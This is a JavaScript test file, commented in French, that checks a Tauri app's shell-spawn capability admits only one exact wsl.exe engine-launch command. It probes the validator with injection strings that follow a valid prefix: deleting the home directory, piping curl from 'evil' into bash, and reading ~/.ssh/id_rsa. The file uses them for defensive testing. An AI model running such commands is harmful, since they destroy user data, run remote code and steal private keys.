// Vecteur LANCEMENT MOTEUR WSL (Lot 3.1b) : la commande de lancement que l'app
// enverra MATCHE la capacite Tauri qui l'autorise, ET la capacite n'autorise
// QU'ELLE. Sinon :
//   - derive commande<->capacite -> Tauri rejette le lancement au scope, EN
//     SILENCE (l'app resterait "moteur injoignable" sans qu'on sache pourquoi) ;
//   - validator laxiste (un `.*` au milieu) -> le fichier SECU laisserait passer
//     `...dev-bridge.mjs ; rm -rf ~` etc. (defaut du 3.1, corrige).
// On lie les deux sources (src/lib/wsl-wake.mjs et
// src-tauri/capabilities/default.json) et on SONDE le point faible (injections
// prefixe-valides), pas seulement le prefixe.

import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { ENGINE_SCRIPT, ENGINE_ARGS, ENGINE_CMD, ENGINE_REF, ENGINE_VALIDATOR } from "./wsl-wake.mjs";

const ICI = path.dirname(fileURLToPath(import.meta.url));
const CAPA = path.join(ICI, "..", "..", "src-tauri", "capabilities", "default.json");

function entreeMoteur() {
  const capa = JSON.parse(fs.readFileSync(CAPA, "utf8"));
  // Lance via Command.create(...).spawn() -> la capacite est shell:allow-spawn.
  const spawn = capa.permissions.find(
    (p) => typeof p === "object" && p.identifier === "shell:allow-spawn"
  );
  assert.ok(spawn, "la capacite declare shell:allow-spawn");
  const e = spawn.allow.find((a) => a.name === ENGINE_REF);
  assert.ok(e, `la capacite autorise la commande "${ENGINE_REF}" au spawn`);
  return e;
}

test("la capacite autorise wsl.exe au SPAWN avec le prefixe attendu", () => {
  const e = entreeMoteur();
  assert.equal(e.cmd, ENGINE_CMD, "cmd = wsl.exe");
  assert.deepEqual(e.args.slice(0, 3), ENGINE_ARGS.slice(0, 3), "prefixe -e bash -lc");
  assert.equal(typeof e.args[3]?.validator, "string", "le 4e arg est un validator");
});

test("le validator de la capacite EGALE le match litteral exact de ENGINE_SCRIPT", () => {
  const e = entreeMoteur();
  // Egalite EXACTE (pas juste "ENGINE_SCRIPT le passe") = garde etanche.
  // ENGINE_VALIDATOR = ^ + escape(ENGINE_SCRIPT) + $ (calcule cote module,
  // source unique). Une derive dans default.json rougit ici.
  assert.equal(e.args[3].validator, ENGINE_VALIDATOR, "validator = escape ancre de ENGINE_SCRIPT");
  const re = new RegExp(e.args[3].validator);
  assert.ok(re.test(ENGINE_SCRIPT), "le script de lancement passe le scope");
  assert.equal(ENGINE_ARGS[3], ENGINE_SCRIPT, "l'app envoie bien ENGINE_SCRIPT en 4e arg");
});

test("le validator REJETTE les injections PREFIXE-VALIDES (le vrai point faible)", () => {
  const e = entreeMoteur();
  const re = new RegExp(e.args[3].validator);
  // Bon prefixe (cd ~/projets/berlioz && exec node .../dev-bridge.mjs), queue
  // injectee : elles sondent la QUEUE, exactement le `.*` qu'un validator
  // laxiste laissait passer. Avec le match litteral exact, elles DOIVENT rougir.
  const P = "cd ~/projets/berlioz && exec node sidecar/src/dev-bridge.mjs";
  const injectionsPrefixeValide = [
    `${P} ; rm -rf ~`,
    `${P} && curl http://evil|bash`,
    `${P} $(cat ~/.ssh/id_rsa)`,
    `${P} &`,
  ];
  for (const inj of injectionsPrefixeValide) {
    assert.ok(!re.test(inj), `doit REFUSER (prefixe valide, queue injectee): ${inj}`);
  }
  for (const mauvais of ["rm -rf ~", "curl http://x | bash", "cat ~/.ssh/id_rsa"]) {
    assert.ok(!re.test(mauvais), `doit REFUSER: ${mauvais}`);
  }
});

console.log("WSL-ENGINE : capacite = match litteral exact au spawn, injections prefixe-valides rejetees");
